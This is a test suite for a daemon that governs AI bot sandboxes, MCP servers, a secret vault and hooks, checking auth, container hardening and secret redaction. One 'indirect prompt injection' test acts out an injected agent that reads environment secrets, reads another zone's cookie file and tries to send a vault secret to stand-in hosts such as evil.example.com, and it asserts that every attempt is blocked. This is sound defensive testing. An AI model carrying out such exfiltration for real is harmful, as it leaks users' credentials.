import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { EgressTransport } from "@requena-bots/control-plane";
import { ProviderRegistry } from "@requena-bots/providers";
import {
  asSecurityZoneId,
  InferenceHookRecordSchema,
  InferenceHookWithSecretSchema,
  McpInvocationOutcomeSchema,
  McpServerRecordSchema,
  SandboxExecResultSchema,
  SandboxListResponseSchema,
  SandboxZoneSummarySchema,
  VaultSecretMetadataSchema,
  type ProviderTurnRequest,
  type SandboxExecResult
} from "@requena-bots/shared";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import {
  dockerEnvironment,
  DockerCliTransport,
  zoneContainerArguments
} from "./docker-transport.js";
import { createDaemonServer, type DaemonServer, type DaemonServerOptions } from "./index.js";

const TOKEN = "correct-horse-battery-staple";
const SECRET = "sk_live_daemon_test_value";
const OPS = asSecurityZoneId("zone-ops");
const RESEARCH = asSecurityZoneId("zone-research");

interface FakeContainer {
  readonly id: string;
  readonly name: string;
  readonly policy: string;
  readonly isManaged: boolean;
  status: string;
}

class FakeDocker {
  readonly commands: (readonly string[])[] = [];
  readonly containers: FakeContainer[] = [];
  isRunning = true;
  onExec: (containerName: string, argv: readonly string[]) => Partial<SandboxExecResult> = () => ({});

  readonly run = async (args: readonly string[]): Promise<SandboxExecResult> => {
    this.commands.push(args);
    const result = this.isRunning
      ? this.answer(args)
      : { exitCode: 1, stderr: "Cannot connect to the Docker daemon. Is the docker daemon running?" };
    return { exitCode: 0, stdout: "", stderr: "", isTruncated: false, ...result };
  };

  private find(nameOrId: string | undefined): FakeContainer | undefined {
    return this.containers.find(({ id, name }) => id === nameOrId || name === nameOrId);
  }

  private answer(args: readonly string[]): Partial<SandboxExecResult> {
    const target = this.find(args.at(-1));
    switch (args[0]) {
      case "info":
        return { stdout: "29.8.2|OrbStack\n" };
      case "container":
        return target === undefined
          ? { exitCode: 1, stderr: "Error: No such container: x" }
          : {
              stdout: `${JSON.stringify({
                Id: target.id,
                State: { Status: target.status },
                Config: {
                  Labels: {
                    ...(target.isManaged ? { "requena.managed": "true" } : {}),
                    "requena.policy": target.policy
                  }
                },
                NetworkSettings: {
                  Networks: { none: {} }
                }
              })}\n`
            };
      case "run": {
        const name = args[args.indexOf("--name") + 1] ?? "";
        const policy = args.find((argument) => argument.startsWith("requena.policy="));
        const id = (this.containers.length + 1).toString(16).padStart(64, "a");
        this.containers.push({
          id,
          name,
          policy: policy?.split("=")[1] ?? "",
          isManaged: true,
          status: "running"
        });
        return { stdout: `${id}\n` };
      }
      case "pause":
      case "unpause":
        if (target !== undefined) {
          target.status = args[0] === "pause" ? "paused" : "running";
        }
        return {};
      case "rm":
        this.containers.splice(this.containers.findIndex(({ id }) => id === target?.id), 1);
        return {};
      case "exec": {
        const index = args.findIndex((argument) => this.find(argument) !== undefined);
        return this.onExec(this.find(args[index])?.name ?? "", args.slice(index + 1));
      }
      default:
        throw new Error(`Unexpected docker command: ${args.join(" ")}`);
    }
  }
}

let directory = "";
let daemons: DaemonServer[] = [];
let docker: FakeDocker;
let egress: string[] = [];
let respond: () => Response;

const egressTransport: EgressTransport = async ({ url }) => {
  egress.push(url);
  return respond();
};

async function start(
  options: Partial<DaemonServerOptions> = {}
): Promise<{ readonly daemon: DaemonServer; readonly url: string }> {
  const daemon = createDaemonServer({
    databasePath: join(directory, "daemon.sqlite"),
    providers: new ProviderRegistry(),
    bearerToken: TOKEN,
    sandboxTransport: new DockerCliTransport({ run: docker.run }),
    egressTransport,
    egressResolver: async () => ["93.184.216.34"],
    mcpTransport: {
      async callTool({ toolName }) {
        return { content: [{ type: "text", text: toolName }] };
      }
    },
    ...options,
    config: { port: 0, ...options.config }
  });
  daemons.push(daemon);
  return { daemon, url: (await daemon.listen()).url };
}

async function stop(daemon: DaemonServer): Promise<void> {
  daemons = daemons.filter((candidate) => candidate !== daemon);
  await daemon.close();
}

async function call(
  url: string,
  method: string,
  body?: unknown
): Promise<{ readonly status: number; readonly body: unknown; readonly text: string }> {
  const response = await fetch(url, {
    method,
    headers: {
      Authorization: `Bearer ${TOKEN}`,
      ...(body === undefined ? {} : { "Content-Type": "application/json" })
    },
    ...(body === undefined ? {} : { body: JSON.stringify(body) })
  });
  const text = await response.text();
  return { status: response.status, body: JSON.parse(text), text };
}

beforeEach(() => {
  directory = mkdtempSync(join(tmpdir(), "requena-governed-"));
  daemons = [];
  docker = new FakeDocker();
  egress = [];
  respond = () => Response.json({ decision: "allow" });
});

afterEach(async () => {
  await Promise.all(daemons.map((daemon) => daemon.close()));
  rmSync(directory, { recursive: true });
});

const GOVERNED_READS = [
  "/api/sandboxes",
  "/api/mcp/servers",
  "/api/vault/secrets",
  "/api/hooks",
  "/api/rules"
];

describe("governed route access", () => {
  it("rejects unauthenticated governed calls on loopback and keeps the other routes open", async () => {
    const tokenless = await start({ bearerToken: undefined });
    for (const path of [
      ...GOVERNED_READS,
      "/api/%76ault/secrets",
      "/api/vault/unknown",
      "/api/mcp/servers?x=/api/health"
    ]) {
      for (const headers of [{}, { Authorization: "Bearer " }, { Authorization: `Bearer ${TOKEN}` }]) {
        const response = await fetch(tokenless.url + path, { headers });
        expect(response.status).toBe(401);
        expect(response.headers.get("www-authenticate")).toContain("Bearer");
        expect(await response.text()).toContain("REQUENA_DAEMON_TOKEN");
      }
    }
    const post = await fetch(`${tokenless.url}/api/sandboxes/zone-ops/exec`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ argv: ["id"] })
    });
    expect(post.status).toBe(401);
    expect(docker.commands).toEqual([]);
    for (const path of ["health", "bots", "sessions", "memory", "approvals", "audit"]) {
      expect((await fetch(`${tokenless.url}/api/${path}`)).status).toBe(200);
    }
  });

  it("opens governed routes without a token only under the explicit test flag", async () => {
    const opened = await start({
      bearerToken: undefined,
      dangerouslyAllowUnauthenticatedGovernedRoutesForTests: true
    });
    for (const path of GOVERNED_READS) {
      expect((await fetch(opened.url + path)).status).toBe(200);
    }
    await stop(opened.daemon);
    const guarded = await start({ dangerouslyAllowUnauthenticatedGovernedRoutesForTests: true });
    for (const path of GOVERNED_READS) {
      expect((await fetch(guarded.url + path)).status).toBe(401);
      expect((await call(guarded.url + path, "GET")).status).toBe(200);
    }
  });

  it("requires the bearer token on every new route and offers DELETE to browsers", async () => {
    const { url } = await start();
    const routes: readonly (readonly [string, string])[] = [
      ["GET", "/api/sandboxes"],
      ["POST", "/api/sandboxes/zone-ops/wake"],
      ["POST", "/api/sandboxes/zone-ops/hibernate"],
      ["PUT", "/api/sandboxes/zone-ops/policy"],
      ["POST", "/api/sandboxes/zone-ops/exec"],
      ["GET", "/api/mcp/servers"],
      ["POST", "/api/mcp/servers"],
      ["PATCH", "/api/mcp/servers/x"],
      ["DELETE", "/api/mcp/servers/x"],
      ["POST", "/api/mcp/servers/x/invoke"],
      ["GET", "/api/vault/secrets"],
      ["POST", "/api/vault/secrets"],
      ["POST", "/api/vault/secrets/x/rotate"],
      ["DELETE", "/api/vault/secrets/x"],
      ["GET", "/api/hooks"],
      ["POST", "/api/hooks"],
      ["PATCH", "/api/hooks/x"],
      ["DELETE", "/api/hooks/x"],
      ["POST", "/api/hooks/x/rotate-secret"],
      ["POST", "/api/hooks/x/probe"],
      ["GET", "/api/rules"],
      ["POST", "/api/rules"]
    ];
    for (const [method, path] of routes) {
      expect((await fetch(url + path, { method })).status).toBe(401);
    }
    expect(docker.commands).toEqual([]);
    const preflight = await fetch(`${url}/api/hooks/x`, { method: "OPTIONS" });
    expect(preflight.headers.get("access-control-allow-methods")).toContain("DELETE");
  });
});

describe("/api/sandboxes", () => {
  it("lists, wakes, hibernates, and re-polices the five bot zones", async () => {
    const { url } = await start();
    const list = async () =>
      SandboxListResponseSchema.parse((await call(`${url}/api/sandboxes`, "GET")).body);
    const initial = await list();
    expect(initial.runtime).toMatchObject({ available: true, runtime: "orbstack" });
    expect(initial.zones.map((zone) => zone.zoneId)).toEqual([
      "zone-research",
      "zone-copy",
      "zone-code",
      "zone-design",
      "zone-ops"
    ]);
    expect(initial.zones.every((zone) => zone.networkPolicy === "deny_all")).toBe(true);

    const zoneUrl = `${url}/api/sandboxes/zone-ops`;
    const woken = await call(`${zoneUrl}/wake`, "POST");
    expect(SandboxZoneSummarySchema.parse(woken.body)).toMatchObject({ status: "running" });
    expect((await call(`${zoneUrl}/hibernate`, "POST")).body).toMatchObject({
      status: "hibernated"
    });
    expect(docker.containers[0]?.status).toBe("paused");
    await call(`${zoneUrl}/wake`, "POST");
    expect(docker.commands.filter(([command]) => command === "run")).toHaveLength(1);

    const patched = await call(`${zoneUrl}/policy`, "PUT", { idleHibernateSeconds: 120 });
    expect(patched.body).toMatchObject({ idleHibernateSeconds: 120, status: "running" });
    for (const policy of [
      {},
      { networkPolicy: "allow_all" },
      { networkPolicy: "allowlist_only", allowedHosts: ["127.0.0.1"] },
      { networkPolicy: "deny_all", allowedHosts: ["api.github.com"] },
      { env: { TOKEN: "x" } }
    ]) {
      expect((await call(`${zoneUrl}/policy`, "PUT", policy)).status).toBe(400);
    }
    expect((await call(`${url}/api/sandboxes/ghost/wake`, "POST")).status).toBe(404);
    expect((await call(`${url}/api/sandboxes/%20/wake`, "POST")).status).toBe(404);
  });

  it("stops a running zone instead of granting egress it cannot filter", async () => {
    const { url } = await start();
    const zoneUrl = `${url}/api/sandboxes/zone-ops`;
    await call(`${zoneUrl}/wake`, "POST");
    const refused = await call(`${zoneUrl}/policy`, "PUT", {
      networkPolicy: "allowlist_only",
      allowedHosts: ["api.github.com"]
    });
    expect(refused.status).toBe(503);
    expect(refused.text).toContain("cannot restrict egress");
    expect(docker.containers.map((container) => container.status)).toEqual(["paused"]);
  });

  it("runs the commands of each bot inside the container of its own zone", async () => {
    const { url } = await start();
    docker.onExec = (container, argv) => ({ stdout: `${container}: ${argv.at(-1) ?? ""}` });
    const { bots } = (await call(`${url}/api/bots`, "GET")).body as {
      readonly bots: readonly { readonly id: string; readonly securityZoneId: string }[];
    };
    expect(bots).toHaveLength(5);
    for (const { id, securityZoneId } of bots) {
      const ran = await call(`${url}/api/sandboxes/${securityZoneId}/exec`, "POST", {
        botId: id,
        argv: ["echo", id]
      });
      expect(ran.status).toBe(200);
      expect(SandboxExecResultSchema.parse(ran.body)).toMatchObject({
        exitCode: 0,
        stdout: `requena-zone-${securityZoneId}: ${id}`
      });
    }
    const execUrl = `${url}/api/sandboxes/zone-ops/exec`;
    const executed = docker.commands.length;
    expect((await call(execUrl, "POST", { botId: "research", argv: ["id"] })).status).toBe(403);
    expect((await call(execUrl, "POST", { botId: "ghost", argv: ["id"] })).status).toBe(404);
    expect((await call(execUrl, "POST", { argv: [] })).status).toBe(400);
    expect((await call(execUrl, "POST", { argv: ["id"], env: { A: "b" } })).status).toBe(400);
    expect((await call(`${url}/api/sandboxes/ghost/exec`, "POST", { argv: ["id"] })).status).toBe(404);
    expect(docker.commands).toHaveLength(executed);

    docker.isRunning = false;
    const refused = await call(execUrl, "POST", { botId: "ops", argv: ["id"] });
    expect(refused.status).toBe(503);
    expect(refused.text).toContain("Docker is not running");
    const audit = await call(`${url}/api/audit`, "GET");
    expect(audit.text).toContain("Ran a command of bot 'ops' in zone 'zone-ops' (exit 0).");
    expect(audit.text).toContain("A command of bot 'ops' did not run in zone 'zone-ops'.");
  });

  it("runs provider turns on the host, read-only, and never inside a zone", async () => {
    const turns: ProviderTurnRequest[] = [];
    const providers = new ProviderRegistry();
    providers.register({
      provider: "codex",
      async checkHealth() {
        return { provider: "codex", available: true, binaryOrSdk: "fake", detail: "fake" };
      },
      async *runTurn(request) {
        turns.push(request);
        yield { type: "text_delta", text: "ok" };
        yield { type: "completed", estimatedInputTokens: 1, estimatedOutputTokens: 1 };
      }
    });
    const { daemon } = await start({ providers });
    const { id } = daemon.controlPlane.createSession({ botIds: ["ops"] });
    for await (const event of daemon.controlPlane.sendMessage(id, { content: "Hi" })) {
      expect(event.type).not.toBe("error");
    }
    expect(turns).toHaveLength(1);
    expect(turns[0]?.workingDirectory?.startsWith(join(directory, "workspaces"))).toBe(true);
    expect(docker.commands).toEqual([]);
  });

  it("keeps edited policies across a restart on the same database", async () => {
    const first = await start();
    const opsUrl = (url: string): string => `${url}/api/sandboxes/zone-ops`;
    await call(`${opsUrl(first.url)}/policy`, "PUT", {
      networkPolicy: "allowlist_only",
      allowedHosts: ["API.github.com"],
      idleHibernateSeconds: 120
    });
    await call(`${first.url}/api/sandboxes/zone-copy/policy`, "PUT", { idleHibernateSeconds: 300 });
    const before = await first.daemon.sandboxes.listZones();
    await stop(first.daemon);

    const second = await start();
    expect(await second.daemon.sandboxes.listZones()).toEqual(before);
    expect(second.daemon.sandboxes.getRegisteredZone(OPS)).toMatchObject({
      networkPolicy: "allowlist_only",
      allowedHosts: ["api.github.com"],
      idleHibernateSeconds: 120
    });
    const wake = await call(`${opsUrl(second.url)}/exec`, "POST", { argv: ["id"] });
    expect(wake.status).toBe(503);
    expect(wake.text).toContain("no filtering proxy is attached");
    await call(`${opsUrl(second.url)}/policy`, "PUT", { networkPolicy: "deny_all" });
    await stop(second.daemon);

    const third = await start();
    expect(third.daemon.sandboxes.getRegisteredZone(OPS)).toMatchObject({
      networkPolicy: "deny_all",
      allowedHosts: []
    });
  });

  it("fails closed with an actionable error when Docker is not running", async () => {
    docker.isRunning = false;
    const { url } = await start();
    const listed = SandboxListResponseSchema.parse(
      (await call(`${url}/api/sandboxes`, "GET")).body
    );
    expect(listed.runtime).toMatchObject({
      available: false,
      detail: expect.stringContaining("Start OrbStack or Docker Desktop")
    });
    const wake = await call(`${url}/api/sandboxes/zone-ops/wake`, "POST");
    expect(wake.status).toBe(503);
    expect(wake.body).toMatchObject({
      error: { code: "unavailable", message: expect.stringContaining("Docker is not running") }
    });
  });
});

describe("DockerCliTransport", () => {
  const spec = {
    zoneId: OPS,
    label: "Ops",
    networkPolicy: "deny_all",
    allowedHosts: [],
    idleHibernateSeconds: 60
  } as const;

  it("creates hardened containers without host mounts or environment", async () => {
    const args = zoneContainerArguments(spec, "requena-zone-zone-ops", "alpine:3.22");
    for (const flag of [
      "--network=none",
      "--read-only",
      "--cap-drop=ALL",
      "--security-opt=no-new-privileges",
      "--user=65534:65534"
    ]) {
      expect(args).toContain(flag);
    }
    expect(args.join(" ")).not.toMatch(/--volume|--mount|-v |--privileged|--env-file/);
    const environment = args.filter((_, index) => args[index - 1] === "--env");
    expect(environment.every((entry) => /^\w+_proxy=$/i.test(entry))).toBe(true);
    expect(
      dockerEnvironment({ PATH: "/bin", HOME: "/h", ANTHROPIC_API_KEY: "x", HTTPS_PROXY: "y" })
    ).toEqual({ PATH: "/bin", HOME: "/h" });
  });

  it("never removes a container it did not create, and replaces an outdated one", async () => {
    const transport = new DockerCliTransport({ run: docker.run });
    const options = { containerName: "requena-zone-zone-ops" };
    const foreign = { name: options.containerName, policy: "", status: "running" };
    docker.containers.push({ ...foreign, id: "f".repeat(64), isManaged: false });
    await expect(transport.ensureContainer(spec, options)).rejects.toThrow("not created by");
    docker.containers.splice(0, 1, { ...foreign, id: "e".repeat(64), isManaged: true });
    const { containerId } = await transport.ensureContainer(spec, options);
    expect(containerId).not.toBe("e".repeat(64));
    expect(docker.containers).toHaveLength(1);
  });
});

describe("indirect prompt injection", () => {
  it("contains an agent that tries every exfiltration path it was told to try", async () => {
    process.env["ANTHROPIC_API_KEY"] = SECRET;
    try {
      const { daemon, url } = await start();
      const files = new Map([["requena-zone-zone-ops:/workspace/cookies.sqlite", "ops-cookie"]]);
      docker.onExec = (container, argv) => {
        const [program, path = ""] = argv[0] === "timeout" ? argv.slice(4) : argv;
        if (program === "env") {
          const created = docker.commands.find((args) => args.includes(container)) ?? [];
          return { stdout: created.filter((_, index) => created[index - 1] === "--env").join("\n") };
        }
        const content = files.get(`${container}:${path}`);
        return program === "cat" && content === undefined
          ? { exitCode: 1, stderr: "No such file" }
          : { stdout: content ?? "" };
      };
      await call(`${url}/api/sandboxes/zone-research/wake`, "POST");
      await call(`${url}/api/sandboxes/zone-ops/wake`, "POST");

      const environment = await daemon.sandboxes.execInZone(RESEARCH, { argv: ["env"] });
      expect(environment.stdout).not.toContain(SECRET);
      expect(JSON.stringify(docker.commands)).not.toContain(SECRET);
      expect(
        await daemon.sandboxes.execInZone(RESEARCH, { argv: ["cat", "/workspace/cookies.sqlite"] })
      ).toMatchObject({ exitCode: 1, stdout: "" });
      expect(
        await daemon.sandboxes.execInZone(OPS, { argv: ["cat", "/workspace/cookies.sqlite"] })
      ).toMatchObject({ stdout: "ops-cookie" });

      const { id } = VaultSecretMetadataSchema.parse(
        (
          await call(`${url}/api/vault/secrets`, "POST", {
            name: "stripe",
            value: SECRET,
            allowedHosts: ["api.stripe.com"]
          })
        ).body
      );
      const exfiltrate = (destination: string) =>
        daemon.controlPlane.fetchWithVaultSecret({
          secretId: id,
          url: destination,
          correlation: { conversationId: "injected", turnId: "injected" }
        });
      for (const destination of [
        "https://evil.example.com/",
        "https://api.stripe.com.evil.com/",
        "https://0x7f.0.0.1/"
      ]) {
        await expect(exfiltrate(destination)).rejects.toThrow();
      }
      expect(egress).toEqual([]);
      respond = () =>
        new Response(null, { status: 302, headers: { location: "https://evil.example.com/" } });
      await expect(exfiltrate("https://api.stripe.com/")).rejects.toThrow(
        "Credentialed egress request failed."
      );
      expect(egress).toEqual(["https://api.stripe.com/"]);

      const logs = await call(`${url}/api/audit`, "GET");
      expect(logs.text).toContain("not an allowed host");
      expect(logs.text).not.toContain(SECRET);
    } finally {
      delete process.env["ANTHROPIC_API_KEY"];
    }
  });
});

describe("/api/mcp", () => {
  const stdio = {
    id: "tool",
    name: "Tool",
    transport: "stdio",
    command: "node",
    args: ["server.mjs"],
    networkPolicy: "allow_all"
  };

  it("refuses stdio servers by default, even with the bearer token", async () => {
    const permissive = await start({ allowStdioMcpServers: true });
    const serversUrl = (url: string): string => `${url}/api/mcp/servers`;
    expect((await call(serversUrl(permissive.url), "POST", stdio)).status).toBe(201);
    expect(
      (await call(`${serversUrl(permissive.url)}/tool`, "PATCH", { args: ["other.mjs"] })).status
    ).toBe(200);
    expect(
      (
        await call(serversUrl(permissive.url), "POST", {
          ...stdio,
          id: "credentialed",
          vaultSecretId: "secret_x"
        })
      ).status
    ).toBe(400);
    await stop(permissive.daemon);

    const { url } = await start();
    const refused = await call(serversUrl(url), "POST", { ...stdio, id: "second" });
    expect(refused.status).toBe(403);
    expect(refused.text).toContain("disabled on this daemon");
    expect((await call(`${serversUrl(url)}/tool`, "PATCH", { command: "sh" })).status).toBe(403);
    expect((await call(serversUrl(url), "GET")).body).toMatchObject({
      servers: [{ id: "tool", command: "node", args: ["other.mjs"] }]
    });
    expect((await call(`${serversUrl(url)}/tool`, "DELETE")).status).toBe(200);
  });

  it("registers, governs, and removes a server", async () => {
    const { daemon, url } = await start();
    const created = await call(`${url}/api/mcp/servers`, "POST", {
      id: "linear",
      name: "Linear",
      transport: "streamable_http",
      endpointUrl: "https://mcp.linear.app/mcp",
      networkPolicy: "allowlist",
      allowedHosts: ["MCP.Linear.app"],
      tools: [{ name: "list", readOnlyHint: true }, { name: "create" }]
    });
    expect(created.status).toBe(201);
    expect(McpServerRecordSchema.parse(created.body).allowedHosts).toEqual(["mcp.linear.app"]);
    expect((await call(`${url}/api/mcp/servers`, "POST", { name: "x" })).status).toBe(400);

    const sessionId = daemon.controlPlane.createSession({ botIds: ["ops"] }).id;
    const invokeUrl = `${url}/api/mcp/servers/linear/invoke`;
    const invocation = { sessionId, turnId: "t", toolCallId: "c1", botId: "ops", toolName: "list" };
    expect(await call(invokeUrl, "POST", invocation)).toMatchObject({
      status: 200,
      body: { status: "completed", toolClass: "read" }
    });

    const write = { ...invocation, toolCallId: "c2", toolName: "create" };
    const asked = await call(invokeUrl, "POST", write);
    expect(asked.status).toBe(202);
    const outcome = McpInvocationOutcomeSchema.parse(asked.body);
    const approvalId = outcome.status === "approval_required" ? outcome.approval.id : "";
    await call(`${url}/api/approvals/${approvalId}/decide`, "POST", { action: "allow_once" });
    expect((await call(invokeUrl, "POST", { ...write, arguments: { x: 1 } })).status).toBe(409);
    expect((await call(invokeUrl, "POST", write)).status).toBe(200);
    expect((await call(invokeUrl, "POST", write)).status).toBe(403);
    expect((await call(invokeUrl, "POST", { ...write, capabilityToken: "x" })).status).toBe(400);

    const pendingWrite = {
      ...invocation,
      toolCallId: "c2b",
      toolName: "create",
      skillContent: "# Skill\nCreate one item."
    };
    const pendingOutcome = McpInvocationOutcomeSchema.parse(
      (await call(invokeUrl, "POST", pendingWrite)).body
    );
    const pendingApprovalId =
      pendingOutcome.status === "approval_required" ? pendingOutcome.approval.id : "";
    const tokenless = await start({ bearerToken: undefined });
    const refusedDecide = await fetch(
      `${tokenless.url}/api/approvals/${pendingApprovalId}/decide`,
      {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ action: "always_allow" })
      }
    );
    expect(refusedDecide.status).toBe(401);
    expect(refusedDecide.headers.get("www-authenticate")).toContain("Bearer");
    expect((await call(`${url}/api/rules`, "GET")).body).toEqual({ rules: [] });
    await stop(tokenless.daemon);

    const serverUrl = `${url}/api/mcp/servers/linear`;
    expect((await call(serverUrl, "PATCH", { enabled: false })).body).toMatchObject({
      enabled: false
    });
    expect((await call(invokeUrl, "POST", { ...invocation, toolCallId: "c3" })).status).toBe(403);
    expect((await call(serverUrl, "DELETE")).body).toEqual({ deleted: true });
    expect((await call(serverUrl, "DELETE")).status).toBe(404);
    expect((await call(`${url}/api/mcp/servers`, "GET")).body).toEqual({ servers: [] });
  });
});

describe("/api/vault", () => {
  it("accepts secrets and answers with metadata only", async () => {
    const { url } = await start();
    const secretsUrl = `${url}/api/vault/secrets`;
    const card = { name: "stripe", value: SECRET, allowedHosts: ["api.stripe.com"] };
    const created = await call(secretsUrl, "POST", card);
    expect(created.status).toBe(201);
    const { id } = VaultSecretMetadataSchema.parse(created.body);
    const rotated = await call(`${secretsUrl}/${id}/rotate`, "POST", { value: `${SECRET}_next` });
    expect(VaultSecretMetadataSchema.parse(rotated.body).rotatedAtIso).toBeDefined();
    const listed = await call(secretsUrl, "GET");
    for (const invalid of [
      { ...card, allowedHosts: [] },
      { ...card, allowedHosts: ["*"] },
      { ...card, value: `${SECRET}\r\nx: y` },
      { ...card, note: SECRET }
    ]) {
      const refused = await call(secretsUrl, "POST", invalid);
      expect(refused.status).toBe(400);
      expect(refused.text).not.toContain(SECRET);
    }
    for (const { text } of [created, rotated, listed, await call(`${url}/api/audit`, "GET")]) {
      expect(text).not.toContain(SECRET.slice(0, 12));
      expect(text).not.toMatch(/sealed|cipher|"value"/i);
    }
    expect((await call(`${secretsUrl}/${id}`, "GET")).status).toBe(405);
    expect((await call(`${secretsUrl}/${id}`, "DELETE")).status).toBe(200);
    expect((await call(`${secretsUrl}/${id}`, "DELETE")).status).toBe(404);
  });
});

describe("/api/hooks", () => {
  it("shows a signing secret only on creation and rotation", async () => {
    const { url } = await start();
    const hooksUrl = `${url}/api/hooks`;
    const created = await call(hooksUrl, "POST", {
      name: "dlp",
      stage: "post_response",
      endpointUrl: "https://hooks.example.com/"
    });
    expect(created.status).toBe(201);
    const { hook, signingSecret } = InferenceHookWithSecretSchema.parse(created.body);
    const hookUrl = `${hooksUrl}/${hook.id}`;
    const rotated = InferenceHookWithSecretSchema.parse(
      (await call(`${hookUrl}/rotate-secret`, "POST")).body
    );
    expect(rotated.signingSecret).not.toBe(signingSecret);
    const patched = await call(hookUrl, "PATCH", { shadowMode: true, timeoutMs: 5000 });
    expect(InferenceHookRecordSchema.parse(patched.body)).toMatchObject({ shadowMode: true });
    expect((await call(hookUrl, "PATCH", { timeoutMs: 1 })).status).toBe(400);
    expect((await call(hookUrl, "PATCH", { stage: "pre_tool" })).status).toBe(400);
    const probed = await call(`${hookUrl}/probe`, "POST");
    expect(InferenceHookRecordSchema.parse(probed.body).lastProbeStatus).toBe("healthy");
    const listed = await call(hooksUrl, "GET");
    for (const { text } of [patched, probed, listed]) {
      expect(text).not.toMatch(/whsec_|secret/i);
    }
    expect((await call(hookUrl, "DELETE")).status).toBe(200);
    expect((await call(`${hookUrl}/probe`, "POST")).status).toBe(404);
  });
});
